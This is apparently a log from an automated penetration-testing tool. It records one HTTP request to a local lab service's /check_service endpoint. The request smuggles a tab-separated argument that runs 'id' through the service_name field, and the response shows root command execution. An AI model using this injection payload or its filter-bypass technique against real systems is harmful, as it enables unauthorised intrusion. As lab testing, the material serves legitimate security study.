# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-5
- **Identifier**: bypass_tab_custom_7
- **Call ID**: 3KsCex1LhO4259ns5GLm7pf7NiM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32856
body: '{"service_name": "-t\tcustom\tid"}'
concurrent: 1
content-type: application/json
delay-seconds: 0
https: auto
max-body-size: 4096
method: POST
paths: /check_service
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/1] /check_service -> Status: 200, Size: 90 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-428152949.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /check_service
Status: 200
Size: 90 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sat, 12 Dec 2026 15:23:07 GMT
Content-Type: application/json
Connection: close
Content-Length: 90

{"service_name":"-t\tcustom\tid","status":"uid=0(root) gid=0(root) groups=0(root)\ntrue"}



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /check_service                                     200      90        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
